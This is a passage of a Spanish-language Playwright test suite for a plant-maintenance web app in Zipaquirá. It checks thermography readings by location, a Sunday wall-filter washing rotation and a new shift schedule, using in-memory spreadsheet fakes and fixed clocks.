      const barra = () => [...document.querySelectorAll('#cronSub-z1ter > .avance-reporte :is(.avance-cuenta, .avance-cuando)')].map(x => x.textContent).join(' / ');
      out.rotulo = document.querySelector('label[for="z1ter_equipo"]').textContent;
      out.ubicaciones = [...sel.options].map(o => o.value).filter(Boolean).join();
      out.barra0 = barra();
      const elegir = u => { sel.value = u; sel.dispatchEvent(new Event('change', { bubbles: true })); };
      const quien = () => { const t = document.getElementById('z1ter_tecnico'); t.value = 'Otras'; document.getElementById('z1ter_tecnicoOtro').value = 'Ana Prueba'; };
      const visto = el => { const c = el.cloneNode(true); c.querySelectorAll('.solo-lector').forEach(x => x.remove()); return limpio(c.textContent); };
      quien(); await guardarLecturaFormato('z1ter'); out.sinUbicacion = msg();
      out.formularios = {};
      for (const u of out.ubicaciones.split(',')) {
        elegir(u);
        out.formularios[u] = { puntos: document.querySelectorAll('#z1ter_campos .campos-compactos input').length, avance: document.querySelector('#z1ter_campos .avance-texto')?.textContent,
          grupos: [...document.querySelectorAll('#z1ter_campos [data-grupo-campos]')].map(g => visto(g.querySelector('.titulo-grupo')) + ':' + g.querySelectorAll('input').length).join(' | '),
          sobra: document.documentElement.scrollWidth - innerWidth };
      }
      elegir('Primer piso');
      const grupo = n => [...document.querySelectorAll('#z1ter_campos .grupo-compacto')].find(g => visto(g.querySelector('.titulo-grupo')) === n);
      out.ca3 = [...grupo('CA3').querySelectorAll('label')].map(visto).join(); out.lector = limpio(grupo('CA3').querySelector('label').textContent);
      out.porRenglon = new Set([...grupo('CA3').querySelectorAll('input')].slice(0, 3).map(i => Math.round(i.getBoundingClientRect().bottom))).size;
      out.casilla = { placeholder: grupo('CA3').querySelector('input').placeholder, modo: grupo('CA3').querySelector('input').inputMode };
      const poner = v => Object.entries(v).forEach(([c, x]) => { const i = document.getElementById('z1ter_Ter' + c); i.value = x; i.dispatchEvent(new Event('input', { bubbles: true })); });
      poner({ CA1Arrancador: 'caliente' }); await guardarLecturaFormato('z1ter'); out.noNumero = msg();
      poner({ FotoInicial: 'FLIR0101', CA1Arrancador: '41,5', CA3UPS: '33', TableroDrycoolerP2: '38', FotoFinal: 'FLIR0157' });
      await guardarLecturaFormato('z1ter'); await espera(300);
      out.guardado = msg(); out.barra1 = barra(); out.sigue = document.querySelector('#cronSub-z1ter .avance-sigue')?.textContent;
      out.tabla = [...document.querySelectorAll('#z1ter_tablaWrap th')].map(x => x.textContent).join();
      const p1 = _pestanaFormato('z1ter'), fila = _lecturasFormato.z1ter[0];
      out.doc = limpio(_htmlDocumentoLecturaFormato(p1, fila, true).replace(/<[^>]+>/g, ' '));
      irAPortada('cronograma'); await espera(600);
      out.tarjeta = limpio(document.getElementById('cronTab-z1ter').textContent) ;
      const ap = VARIABLES_APARTADOS.find(a => a.key === 'z1ter');
      out.variables = [ap.etiquetaLista, ...out.ubicaciones.split(',').map(u => ap.fuentes[0].campos(u).length)].join();
      out.horometros = _equipoDeHorasDelReporte('Compresor de Alta Presión #1');

      // Cómo va: los demás días dice cuándo toca o cuántas van; el domingo, que toca hoy.
      const [rep, vib, vdr] = ['z1ter', 'z1vib', 'z1vdr'].map(k => _reportesConAvance('zipaquira').find(x => x.clave === k));
      const est = (x, filas, dia) => { const e = _estadoDeReporte(x, filas, new Date(dia + 'T10:00:00')); return e.texto + '/' + e.tipo; };
      const f = (Fecha, ...us) => us.map(Equipo => ({ Fecha, Hora: '', Equipo })), todas = rep.equipos();
      out.estados = [est(rep, [], '2026-12-28'), est(rep, f('2027-01-01', todas[0], todas[1]), '2027-01-02'), est(rep, [], '2027-01-03'), est(rep, f('2027-01-01', todas[0], todas[1]), '2027-01-03'),
        est(rep, f('2027-01-03', ...todas), '2027-01-03'), est(rep, f('2027-01-03', ...todas), '2027-01-04'), est(rep, f('2027-01-03', todas[0]), '2027-01-12'), est(vib, [], '2027-01-05'), est(vdr, [], '2027-01-05'), est(vdr, [], '2027-01-06')];

      // El Dashboard: una semana es el domingo; no cobra la de ahora y las que faltaron del todo sí.
      const caja = document.createElement('div'); caja.innerHTML = '<div id="terRes"></div><div style="height:200px"><canvas id="terCan"></canvas></div>'; document.body.appendChild(caja);
      await _cargarGraficas();
      const semanal = { ...p1.semanal, equipos: todas, unidad: p1.unidad };
      const cump = (filas, desde, hasta) => {
        _renderCumplimientoReporteTecnico(filas.map(x => ({ ...x, Tecnico: 'Ana Prueba' })), null, 'terRes', 'terCan', '_terPrueba', desde, hasta, 'Equipo', semanal);
        const g = window._terPrueba;
        return { resumen: limpio(document.getElementById('terRes').textContent), dias: g ? g.data.labels.join() : '', valores: g ? g.data.datasets[0].data.join() : '',
          globo: g ? [].concat(g.options.plugins.tooltip.callbacks.label({ dataIndex: 0, raw: g.data.datasets[0].data[0] })).map(limpio).join(' / ') : '' };
      };
      out.antes = cump(f('2027-01-02', todas[0]), '2026-12-28', '2027-01-03').resumen;
      out.completa = cump(f('2027-01-02', ...todas), '2026-12-28', '2027-01-03');
      return out;
    });
    await p.clock.setFixedTime(new Date('2027-01-19T10:30:00-05:00')); // martes, dos semanas después
    const despues = await p.evaluate(async () => {
      const p1 = _pestanaFormato('z1ter'), todas = Object.keys(TERMOGRAFIA_FALCON);
      _renderCumplimientoReporteTecnico(todas.slice(0, 2).map(Equipo => ({ Fecha: '2027-01-03', Equipo, Tecnico: 'Ana Prueba' })), null, 'terRes', 'terCan', '_terPrueba', '2026-12-20', '2027-01-19', 'Equipo', { ...p1.semanal, equipos: todas, unidad: p1.unidad });
      const g = window._terPrueba, res = document.getElementById('terRes').textContent.replace(/\s+/g, ' ').trim();
      g.destroy(); document.getElementById('terRes').parentElement.remove();
      // Con un máximo puesto en Configuración, las casillas siguen chicas.
      const datos = _cfgDesdeFormatoCodigo('z1TermoDecorado', 'z1ter'); datos.campos.find(c => c.col === 'TerSecadorDecorado').max = 60;
      const real = window._cfgActivos, item = { Id: 'x', Datos: datos };
      window._cfgActivos = (sede, tipo) => tipo === 'formato' && sede === 'zipaquira' ? [item] : real(sede, tipo);
      cronMostrarSubTab('z1ter'); await new Promise(x => setTimeout(x, 500));
      const s = document.getElementById('z1ter_equipo'); s.value = 'Decorado'; _lecturaFormatoCambioEquipo('z1ter');
      const out = { dias: g.data.labels.join(), valores: g.data.datasets[0].data.join(), res, compactos: document.querySelectorAll('#z1ter_campos .campos-compactos input').length,
        maximo: document.querySelector('[data-campo-col="TerSecadorDecorado"] .campo-ayuda')?.textContent,
        nota: [...document.querySelectorAll('[data-cumplimiento-formato]')].map(t => t.dataset.cumplimientoFormato + ':' + (t.querySelector('.nota-tenue')?.textContent.match(/Se mide los [\wá]+/) || [''])[0]).join() };
      window._cfgActivos = real;
      return out;
    });
    const hoja = fake.hoja(id1, 'LecturasTermografia') || [[]], val = c => hoja[1]?.[hoja[0].indexOf(c)];
    const F = r.formularios, puntos = Object.values(F).map(x => x.puntos).join();
    check('Termografía en Zipaquirá: las cinco ubicaciones con los 187 puntos de su documento, en su orden, entre la foto inicial y la final',
      r.pestana === 'Termografía' && r.familia === 'alerta' && r.rotulo === 'Ubicación *' && r.ubicaciones === 'Primer piso,Segundo piso,Tercer piso,Sala de emergencia,Decorado' && puntos === '56,51,43,23,14'
      && F['Primer piso'].grupos === 'Foto inicial:1 | CA1:6 | CA2:6 | CA3:7 | CB1:7 | CB2:7 | CB3:7 | CB4:7 | Transformador primer piso:1 | Tablero de control de compresores:4 | Tablero de secadores:2 | Tablero de Drycooler:2 | Foto final:1'
      && F['Segundo piso'].grupos === 'Foto inicial:1 | Tablero de bombas de recirculación:12 | Bombas de recirculación:2 | Secador de baja 1:6 | Secador de baja 2:6 | Secador de baja 3:6 | Secador de baja 4:6 | Tablero segundo piso:2 | Transformador segundo piso:1 | Tablero 110 V segundo piso:1 | Tablero de control del HOC 1:3 | Tablero de control del HOC 2:3 | Tablero de control del HOC 3:3 | Foto final:1'
      && F['Tercer piso'].grupos === 'Foto inicial:1 | Drycooler 1:22 | Drycooler 2:7 | Drycooler 3:7 | Drycooler 4:7 | Foto final:1'
      && F['Sala de emergencia'].grupos === 'Foto inicial:1 | Tablero de emergencia:7 | Transferencia de emergencia:4 | Compresor NX220:6 | Compresor IR160 (respaldo de emergencia):3 | Secador de emergencia:3 | Foto final:1'
      && F['Decorado'].grupos === 'Foto inicial:1 | Tablero principal de decorado:7 | Secador de decorado:1 | Tablero de compresor NXV55:6 | Foto final:1', [r.pestana, r.familia, r.rotulo, puntos, F]);
    check('Termografía: en el celular van tres casillas por renglón, sin desborde, cada una con su nombre corto y el teclado de números',
      r.ca3 === 'Arrancador,Entrada de cables,Salida de cables,Compresor cable 1,Compresor cable 2,Compresor cable 3,UPS' && r.lector === 'CA3: Arrancador' && r.porRenglon === 1
      && r.casilla.placeholder === '°C' && r.casilla.modo === 'decimal' && Object.values(F).every(x => x.sobra <= 0), [r.ca3, r.lector, r.porRenglon, r.casilla]);
    check('Termografía: se guarda por ubicación en su hoja, con las fotos; la barra sube, sigue la próxima ubicación y sale en el documento y en Variables',
      r.sinUbicacion === 'Elige la ubicación.' && /Arrancador del CA1/.test(r.noNumero) && /^Lectura TER-0001\S* de Primer piso guardada\./.test(r.guardado) && hoja.length === 2 && hoja[0].length === 199 && fake.ancho(id1, 'LecturasTermografia') === 199
      && val('Equipo') === 'Primer piso' && val('TerFotoInicial') === 'FLIR0101' && val('TerFotoFinal') === 'FLIR0157' && /^41[.,]5$/.test(val('TerCA1Arrancador')) && val('TerCA3UPS') === '33'
      && r.barra0 === '0 de 5 ubicaciones / Toca hoy, faltan 5' && r.barra1 === '1 de 5 ubicaciones / Toca hoy, faltan 4' && r.sigue === 'Seguir con Segundo piso' && /Toca hoy/.test(r.tarjeta0) && /Van 1 de 5/.test(r.tarjeta)
      && r.tabla === 'Código,Fecha,Hora,Ubicación,Técnico,' && /FLIR0101 CA1 Arrancador 41[.,]5 °C CA3 UPS 33 °C Tablero de Drycooler Punto 2 38 °C/.test(r.doc.replace(/N[uú]mero de foto con la que inicia/i, '')) && !/Formato:/.test(r.doc)
      && r.variables === 'Ubicación,56,51,43,23,14', [r.sinUbicacion, r.noNumero, r.guardado, hoja[0].length, r.barra0, r.barra1, r.sigue, r.tarjeta0, r.tarjeta, r.tabla, r.doc, r.variables]);
    check('Termografía: toca los domingos; entre semana dice cuántas ubicaciones van. Las vibraciones, los días del cronograma: drycoolers el martes y bombas de vacío el sábado',
      JSON.stringify(r.estados) === JSON.stringify(['Este domingo/luego', 'Van 2 de 5/luego', 'Toca hoy/pendiente', 'Van 2 de 5/pendiente', 'Hecho 03/01/hecho', 'Este domingo/luego', 'Este domingo/luego', 'Este sábado/luego', 'Toca hoy/pendiente', 'Falta del martes/pendiente'])
      && /z1vib:Se mide los sábados,z1vdr:Se mide los martes/.test(despues.nota) && /z1ter:Se mide los domingos/.test(despues.nota), [r.estados, despues.nota]);
    check('Termografía en el Dashboard: cada punto es un domingo, cuentan las cinco ubicaciones y no cobra la semana que no ha pasado',
      /La primera toca el domingo 03\/01\/2027/.test(r.antes) && r.completa.dias === '03/01' && r.completa.valores === '100' && /5 de 5 ubicaciones/.test(r.completa.globo) && /Ana Prueba/.test(r.completa.globo)
      && despues.dias === '03/01,10/01,17/01' && despues.valores === '40,0,0' && /2 de 15 reportes · 5 ubicaciones × 3 semanas/.test(despues.res), [r.antes, r.completa, despues]);
    check('Termografía: con un máximo puesto en Configuración, sus casillas siguen iguales y lo muestran', despues.compactos === 14 && despues.maximo === 'Normal: ≤60', despues);
    check('Termografía: sin errores de JS ni avisos', errs.length === 0 && r.avisos.length === 0, [errs, r.avisos]);
    await ctx.close();
  }

  /* ── Filtros de pared por secciones: Turno 2 de los domingos, Zipaquirá 1 (v273) ── */
  {
    const lavado = 'tmp_turno2_2_3', TXT = 'Lavado de filtros de pared, dejar secar y guardar';
    const fila = (f, si, seccion, quien = 'Ana Prueba') => [f, 'turno2', lavado, si ? 'SI' : 'NO', 'Ana Prueba', si ? quien : '', TXT + (seccion ? ' — sección ' + seccion + ' (esquina)' : '')];
    const COLS = ['Fecha', 'TurnoId', 'ActividadId', 'Realizado', 'RealizadoPor', 'OperariosRealizaron', 'ActividadTexto'];
    const abrir = async (filas, cuando, ancho = 390) => {
      const fake = sheetsEnMemoria();
      const { ctx, p, errs } = await nuevaPagina(b, { '**/sheets/v4/**': fake.route });
      await p.setViewportSize({ width: ancho, height: 844 });
      await p.clock.setFixedTime(new Date(cuando));
      const id = await p.evaluate(() => OPERACIONES.zipaquira.spreadsheetId);
      fake.crear(id, 'CronogramaRegistros', [COLS, ...filas]);
      await p.evaluate(async () => {
        document.getElementById('loginOverlay')?.remove(); document.getElementById('pantallaCarga')?.remove();
        googleAccessToken = 'SESS.x'; usuarioRol = 'admin'; currentUser = { name: 'Ana Prueba', email: 'ana@x', initials: 'AP' };
        operacionActual = 'zipaquira'; operacionAutenticada = true; GOOGLE_CONFIG.spreadsheetId = OPERACIONES.zipaquira.spreadsheetId;
        document.body.classList.add('autenticado'); _aplicarRolUI();
        await showPanel('cronograma'); cronMostrarSubTab('temporal'); await new Promise(x => setTimeout(x, 900));
      });
      return { ctx, p, errs, hoja: () => fake.hoja(id, 'CronogramaRegistros') };
    };
    const leer = p => p.evaluate(() => {
      const c = [...document.querySelectorAll('.filtros-pared')].find(x => x.offsetWidth);
      if (!c) return null;
      const t = el => el.textContent.replace(/\s+/g, ' ').trim();
      return { rotulo: t(c.querySelector('.fp-rotulo')), codigo: t(c.querySelector('.fp-grande')), ciclo: t(c.querySelector('.fp-ciclo')),
        hechas: [...c.querySelectorAll('.hecha b')].map(t), toca: [...c.querySelectorAll('.toca b')].map(t), total: c.querySelectorAll('.fp-seccion').length,
        siguiente: t(c.nextElementSibling), veces: document.querySelectorAll('.filtros-pared').length };
    });

    // El primer domingo toca E1-S1; se marca el lavado y la hoja queda al día.
    {
      const { ctx, p, errs, hoja } = await abrir([], '2027-01-03T18:30:00Z');
      const antes = await leer(p);
      check('Filtros de pared: el primer domingo del Turno 2 toca E1-S1, con las 16 secciones a la vista antes de las actividades',
        antes?.rotulo === 'Toca hoy solo' && antes.codigo === 'E1-S1' && antes.total === 16 && antes.hechas.length === 0 && antes.toca.join() === 'E1-S1'
        && antes.ciclo === 'Ciclo N.º 1 · 0 de 16 secciones hechas' && antes.siguiente.startsWith('Retiro de filtros de pared') && antes.siguiente.includes('sección E1-S1 (esquina superior izquierda)'), antes);
      await p.evaluate(id => document.getElementById('cronCheck_' + id).click(), lavado);
      const aviso = await p.evaluate(() => document.querySelector('#modalMarcarCronograma .fp-hoy')?.textContent.replace(/\s+/g, ' ').trim());
      const guardado = await p.evaluate(async id => {
        document.getElementById('modalMarcarCronograma').remove();
        await marcarActividadCronograma(id, 'turno2', '2027-01-03', true, '18:40', '', 'Ana Prueba', '');
        filtrosParedVerHoja('2027-01-03');
        const v = document.querySelector('.ventana-fondo .hecha').textContent.replace(/\s+/g, ' ').trim();
        document.querySelector('.ventana-fondo').remove();
        return v;
      }, lavado);
      const despues = await leer(p), escrita = hoja().at(-1);
      check('Filtros de pared: al marcar el lavado, el asistente avisa la sección, el registro la guarda y la hoja la muestra hecha con fecha y responsables',
        /Solo la sección ?E1-S1/.test(aviso) && escrita.some(c => c === TXT + ' — sección E1-S1 (esquina superior izquierda)')
        && despues.rotulo === 'Ya se lavó' && despues.codigo === 'E1-S1' && despues.hechas.join() === 'E1-S1' && despues.toca.length === 0
        && guardado.includes('Fecha realizado: 03/01/2027') && guardado.includes('Responsables: Ana Prueba') && !errs.length, { aviso, escrita, despues, guardado, errs });
      await ctx.close();
    }

    // Si un domingo no se lava, esa sección sigue de primera.
    {
      const { ctx, p } = await abrir([fila('2027-01-03', true, 'E1-S1'), fila('2027-01-10', false, 'E1-S2')], '2027-01-17T18:30:00Z');
      const hoy = await leer(p);
      const otros = await p.evaluate(() => ['2027-01-02', '2027-01-03', '2027-01-10', '2027-01-24', '2027-01-31'].map(f => {
        const e = _filtrosParedEn(f); return e && [e.toca.codigo, e.lavada, e.sinLavar].join();
      }));
      check('Filtros de pared: un domingo sin lavar deja la misma sección pendiente; cada fecha consultada muestra la suya y las que vienen siguen el orden',
        hoy.codigo === 'E1-S2' && hoy.hechas.join() === 'E1-S1'
        && JSON.stringify(otros) === JSON.stringify([null, 'E1-S1,true,false', 'E1-S2,false,true', 'E1-S3,false,false', 'E1-S4,false,false']), { hoy, otros });
      await ctx.close();
    }

    // Con las 16 hechas empieza el ciclo 2, y una fila sin sección cuenta como la que tocaba.
    {
      const domingo = i => new Date(Date.UTC(2027, 0, 3 + 7 * i)).toISOString().slice(0, 10);
      const codigos = [1, 2, 3, 4].flatMap(e => [1, 2, 3, 4].map(s => `E${e}-S${s}`));
      const { ctx, p, errs } = await abrir(codigos.map((c, i) => fila(domingo(i), true, i === 5 ? '' : c)), domingo(16) + 'T18:30:00Z', 1280);
      const r = await leer(p);
      const orden = await p.evaluate(ds => ds.map(d => _filtrosParedEn(d).toca.codigo).join(), codigos.map((c, i) => domingo(i)));
      const informe = await p.evaluate(async f => {
        const datos = { todosLosRegistros: await _leerTodosRegistrosCronogramaAgrupados(), todasLasFotos: {}, todasLasAdicionales: {}, todasLasEntregas: {} };
        return _seccionesInformeCronograma([f], datos, 'turno2', {});
      }, domingo(4));
      const otroDia = await p.evaluate(() => _htmlCheckpointCronograma(CRONOGRAMA_ZIPAQUIRA.turnos[1].checkpoints.find(c => c.hora === '18:00'), 'lunes', {}, true, 'turno2', '2027-01-04', {}).includes('filtros-pared'));
      check('Filtros de pared: van en orden de E1-S1 a E4-S4, después empieza el ciclo 2, el informe dice la sección y entre semana no aparece',
        orden === codigos.join() && r.codigo === 'E1-S1' && r.ciclo === 'Ciclo N.º 2 · 0 de 16 secciones hechas' && r.hechas.length === 0
        && informe.includes('sección E2-S1 (esquina superior izquierda)') && !otroDia && !errs.length, { r, orden, otroDia, errs });
      await ctx.close();
    }

    // En el celular más angosto cabe sin salirse.
    {
      const { ctx, p } = await abrir([fila('2027-01-03', true, 'E1-S1')], '2027-01-10T18:30:00Z', 320);
      const r = await p.evaluate(() => {
        const c = [...document.querySelectorAll('.filtros-pared')].find(x => x.offsetWidth);
        const cortados = [...c.querySelectorAll('.fp-seccion, .fp-eje-nombre')].filter(x => x.scrollWidth > x.clientWidth + 1).length;
        const filas = [0, 1, 2, 3].map(i => new Set([...c.querySelectorAll('.fp-eje ol')].map(o => Math.round(o.children[i].getBoundingClientRect().top))).size);
        return { sobra: document.documentElement.scrollWidth - innerWidth, cortados, filas, boton: c.querySelector('.fp-ver').offsetHeight };
      });
      check('Filtros de pared: en 320 px la hoja resumida cabe completa, con las filas de los cuatro ejes a la par', r.sobra <= 0 && r.cortados === 0 && r.filas.join() === '1,1,1,1' && r.boton >= 44, r);
      await ctx.close();
    }
  }

  /* ── Cronograma nuevo de Zipaquirá 1, desde el 29/12/2026 (v274) ── */
  {
    const COLS = ['Fecha', 'TurnoId', 'ActividadId', 'Realizado', 'RealizadoPor', 'OperariosRealizaron', 'ActividadTexto'];
    const abrir = async (cuando, filas = []) => {
      const fake = sheetsEnMemoria();
      const { ctx, p, errs } = await nuevaPagina(b, { '**/sheets/v4/**': fake.route });
      await p.setViewportSize({ width: 390, height: 844 });
      await p.clock.setFixedTime(new Date(cuando));
      const id = await p.evaluate(() => OPERACIONES.zipaquira.spreadsheetId);
      fake.crear(id, 'CronogramaRegistros', [COLS, ...filas]);
      await p.evaluate(async () => {
        document.getElementById('loginOverlay')?.remove(); document.getElementById('pantallaCarga')?.remove();
        googleAccessToken = 'SESS.x'; usuarioRol = 'admin'; currentUser = { name: 'Ana Prueba', email: 'ana@x', initials: 'AP' };
        operacionActual = 'zipaquira'; operacionAutenticada = true; GOOGLE_CONFIG.spreadsheetId = OPERACIONES.zipaquira.spreadsheetId;
        document.body.classList.add('autenticado'); _aplicarRolUI();
        await showPanel('cronograma'); cronMostrarSubTab('temporal'); await _cronChecklist;
        window._loVisto = cont => [...cont.querySelectorAll('[id^="cronTexto_"]')].map(x => x.textContent.trim());
      });
      return { ctx, p, errs, id, fake };
    };

    // Cada día y turno, como en el documento.
    {
      const { ctx, p, errs } = await abrir('2027-01-04T18:30:00Z'); // lunes, Turno 2
      const r = await p.evaluate(() => {
        // El comienzo de cada actividad, en corto.
        const CORTO = [[/^Inspección de aspersores/, 'aspersores'], [/^Limpieza de filtros de bomba/, 'filtros bomba'], [/^Retro lavado/, 'retro lavado'], [/^Limpieza de filtros primarios/, 'filtros primarios'],
          [/^Limpieza de Drycooler (\d)/, 'drycooler'], [/^Inspección de filtros de condensados/, 'condensados'], [/^Inspección de contactores y controladores/, 'contactores'], [/^Revisión de válvulas/, 'válvulas'],
          [/^Encender compresor portátil/, 'portátil'], [/cámara termográfica/, 'termográfica'], [/^Primer piso/, 'piso 1'], [/^Segundo piso/, 'piso 2'], [/^Tercer piso/, 'piso 3'],
          [/^Revisión de la plataforma Sistema Integral de Gestión/, 'plataforma'], [/vibraciones de motores .*Drycooler/, 'vib motores'], [/vibraciones de motores .*bombas de vacío/, 'vib vacío'],
          [/^Inspección de sustancias/, 'químicas'], [/^Limpieza de área de decorado/, 'decorado'], [/^Revisión y limpieza de drenajes/, 'drenajes piso 2'], [/^Retiro de filtros de pared/, 'pared retiro'],
          [/^Soplado de filtros de pared/, 'pared soplado'], [/^Lavado de filtros de pared/, 'pared lavado'], [/^Limpieza general compresores/, 'compresores'], [/^Limpieza de secadores/, 'secadores'],
          [/^Revisión, inspección y ajuste de tubería/, 'tubería'], [/^Inspección de trampas/, 'trampas'], [/^Limpieza de sala emergencia/, 'emergencia'], [/bomba sumergible/, 'sumergible'],
          [/^Inspección, limpieza y prueba/, 'drenajes'], [/^Limpieza de equipos de instrumentación/, 'instrumentación'], [/^Lavado de tanques/, 'tanques']];
        const corto = t => { const [re, n] = CORTO.find(([x]) => x.test(t)) || [null, '¿' + t + '?']; return n + (re?.exec(t)[1] || ''); };
        const dias = Object.fromEntries(DIAS_SEMANA_ORDEN.map((d, i) => {
          const fecha = '2027-01-' + String(4 + i).padStart(2, '0');
          return [d, _cronogramaDeFecha('zipaquira', fecha).turnos.map(t => t.checkpoints.map(cp => cp.hora + ' ' + cp.bloques.map(b => b.actividad[d]).filter(Boolean).map(corto).join(', ')).join(' | '))];
        }));
        const textos = CRONOGRAMA_ZIPAQUIRA.turnos.flatMap(t => t.checkpoints.flatMap(cp => cp.bloques.flatMap(b => Object.values(b.actividad))));
        return { dias, sinProcedimiento: [...new Set(textos.filter(t => !_procedimientoDeActividad(t)).map(corto))],
          pasos: ['Limpieza de filtros primarios', 'Inspección de contactores', 'Lavado de tanques', 'Tercer piso'].map(x => _procedimientoDeActividad(textos.find(t => t.startsWith(x))).split(' ').slice(1, 4).join(' ')),
          visto: _loVisto(document.getElementById('cronogramaContenido')).map(corto), titulo: document.querySelector('#cronogramaContenido [style*="font-size:20px"]').textContent,
          ademas: (document.getElementById('cronogramaContenido').textContent.match(/Y revisión de datos en la plataforma de ATERA y SCADA/g) || []).length, aviso: /deshabilitad|no se pueden ejecutar/.test(document.getElementById('panel-cronograma').textContent) };
      });
      const manana = '06:00 aspersores, filtros bomba, retro lavado | 10:00 ', par = ['22:00 compresores | 02:00 trampas, drenajes', '22:00 secadores | 02:00 emergencia, instrumentación'];
      check('Cronograma de Zipaquirá 1: cada día y cada turno tienen las actividades del documento nuevo, y nada más', JSON.stringify(r.dias) === JSON.stringify({
        lunes: [manana + 'filtros primarios, condensados', '14:00 piso 1, plataforma | 18:00 químicas', par[0]],
        martes: [manana + 'drycooler1, contactores', '14:00 piso 2, vib motores | 18:00 decorado', par[1]],
        miercoles: [manana + 'filtros primarios, válvulas', '14:00 piso 1 | 18:00 químicas', par[0]],
        jueves: [manana + 'drycooler2, condensados', '14:00 piso 1, plataforma | 18:00 decorado', par[1]],
        viernes: [manana + 'filtros primarios, contactores', '14:00 piso 1 | 18:00 químicas, drenajes piso 2', par[0]],
        sabado: [manana + 'drycooler3, portátil', '14:00 piso 2, vib vacío | 18:00 decorado', par[1]],
        domingo: [manana + 'drycooler4, termográfica', '14:00 piso 3 | 18:00 pared retiro, pared soplado, pared lavado', '22:00 tubería | 02:00 sumergible, tanques'],
      }), r.dias);
      check('Cronograma: el técnico ve las actividades nuevas del turno, con la revisión en ATERA y SCADA, y sin el aviso de que las de alturas no se pueden hacer',
        r.titulo === 'Turno 2 · Lunes 04/01/2027' && r.visto.join() === 'piso 1,plataforma,químicas' && r.ademas === 2 && !r.aviso, r);
      check('Cronograma: cada actividad abre su procedimiento (los filtros primarios, el de alturas); la plataforma no tiene',
        r.sinProcedimiento.join() === 'plataforma' && r.pasos.join('|') === 'Firmar el permiso|Abrir el tablero|Cerrar las válvulas|Recoger la basura', [r.sinProcedimiento, r.pasos]);
      // La que no tiene procedimiento se marca igual, y guarda su texto.
      await p.evaluate(() => document.getElementById('cronCheck_tmp_turno2_1_2').click()); await p.waitForTimeout(400);
      const paso1 = await p.evaluate(() => { const t = document.querySelector('#modalMarcarCronograma [data-paso="1"]').textContent; document.getElementById('modalMarcarCronograma').remove(); return t; });
      // Una agregada a mano, igual: su descripción.
      const adicional = await p.evaluate(async () => {
        const casilla = document.getElementById('cronNuevaAdicional_turno2'), derecha = x => x.getBoundingClientRect().right;
        window._botonCabe = derecha(casilla.nextElementSibling) <= derecha(casilla.closest('.card'));
        casilla.value = 'Lavar el filtro de la cafetera'; await agregarActividadAdicionalCronograma('turno2', '2027-01-04');
        document.querySelector('#cronAdicionales_turno2 [id^="cronCheck_"]').click(); await new Promise(x => setTimeout(x, 300));
        return document.querySelector('#modalMarcarCronograma [data-paso="1"]').textContent;
      });
      check('Cronograma: al marcar la revisión de la plataforma o una actividad agregada a mano se ve lo que hay que hacer',
        /adjuntar evidencias y dar cierre a las órdenes de trabajo pendientes/.test(paso1) && /Lavar el filtro de la cafetera/.test(adicional) && !errs.length, [paso1, adicional, errs]);
      check('Cronograma: en el celular el botón "+ Agregar" cabe completo en su tarjeta', await p.evaluate(() => window._botonCabe));
      await ctx.close();
    }

    // El día del cambio: el Turno 3 del lunes termina con el anterior y el martes a las 6 empieza el nuevo.
    {
      const fila = (f, turno, id) => [f, turno, id, 'SI', 'Ana Prueba', 'Ana Prueba', ''];
      const { ctx, p, errs } = await abrir('2026-12-29T04:30:00Z', [fila('2026-12-28', 'turno2', 'tmp_turno2_2_2'), fila('2026-12-28', 'turno1', 'tmp_turno1_2_1'), fila('2026-12-28', 'turno1', 'tmp_turno1_2_3'),
        fila('2026-12-29', 'turno1', 'tmp_turno1_1_1'), fila('2026-10-05', 'turno1', 'zpq_t1_10am_1')]);
      const r = await p.evaluate(async () => {
        const ver = () => document.getElementById('cronogramaContenido').textContent.replace(/\s+/g, ' ');
        const consulta = async f => { document.getElementById('cronConsultaFecha').value = f; await consultarCronogramaFecha(); const c = document.getElementById('cronogramaConsultaResultado');
          return { textos: _loVisto(c), marcadas: [...c.querySelectorAll('[id^="cronCheck_"]')].filter(x => x.checked).map(x => x.id.slice(10)).join() }; };
        const out = { noche: ver(), textoNoche: _textoDeActividadCronograma('tmp_turno1_2_1', '2026-12-28'), textoLunesNuevo: _textoDeActividadCronograma('tmp_turno1_2_1', '2027-01-04') };
        out.lunes = await consulta('2026-12-28'); out.martes = await consulta('2026-12-29'); out.octubre = await consulta('2026-10-05');
        const datos = { todosLosRegistros: await _leerTodosRegistrosCronogramaAgrupados(), todasLasFotos: {}, todasLasAdicionales: {}, todasLasEntregas: {} };
        out.informe = (await _seccionesInformeCronograma(['2026-12-28', '2026-12-29'], datos, '', {})).split('section-title').slice(1);
        document.getElementById('cronDashDesde').value = '2026-12-28'; document.getElementById('cronDashHasta').value = '2026-12-28';
        await renderDashboardCronograma(); out.dashboard = document.getElementById('cronDashResumen').textContent.replace(/\s+/g, ' ');
        return out;
      });
      const tiene = (lista, x) => lista.some(t => t.includes(x));
      check('Cronograma: el Turno 3 que empezó el lunes 28 termina con el cronograma anterior', /Turno 3 · Lunes 28\/12\/2026/.test(r.noche) && /Purga de anillos/.test(r.noche) && !/SCADA/.test(r.noche), r.noche.slice(0, 400));
      check('Cronograma: los días anteriores al 29/12 se consultan con las actividades que tenían, y desde ese día con las nuevas',
        tiene(r.lunes.textos, 'Inspección y soplado de compresores') && tiene(r.lunes.textos, 'vibraciones de motores') && !tiene(r.lunes.textos, 'filtros primarios') && r.lunes.marcadas === 'tmp_turno1_2_1,tmp_turno1_2_3,tmp_turno2_2_2'
        && tiene(r.martes.textos, 'vibraciones de motores') && !tiene(r.martes.textos, 'Purga') && !tiene(r.martes.textos, 'inventario de herramienta') && r.martes.textos.length === 11 && r.martes.marcadas === 'tmp_turno1_1_1'
        && r.octubre.marcadas === 'zpq_t1_10am_1' && tiene(r.octubre.textos, 'filtros primarios') && /^Inspección y soplado/.test(r.textoNoche) && /^Limpieza de filtros primarios/.test(r.textoLunesNuevo), r);
      check('Cronograma: el informe y el Dashboard también usan el cronograma de cada fecha',
        /Inspección y soplado/.test(r.informe[0]) && /Purga/.test(r.informe[2]) && !/Purga/.test(r.informe.slice(3).join('')) && /vibraciones de motores/.test(r.informe[4]) && /Turno 1: .*\(2\/7\)/.test(r.dashboard) && /Turno 2: .*\(1\/6\)/.test(r.dashboard) && !errs.length,
        [r.informe.map(x => x.length), r.dashboard, errs]);
      await ctx.close();
    }
  }

  // Extintores de Zipaquirá 1 con la codificación de la sala y su tipo en la ficha (v275).
  {
    const fake = sheetsEnMemoria();
    const { ctx, p, errs } = await nuevaPagina(b, { '**/sheets/v4/**': fake.route });
    const id = await p.evaluate(() => OPERACIONES.zipaquira.spreadsheetId);
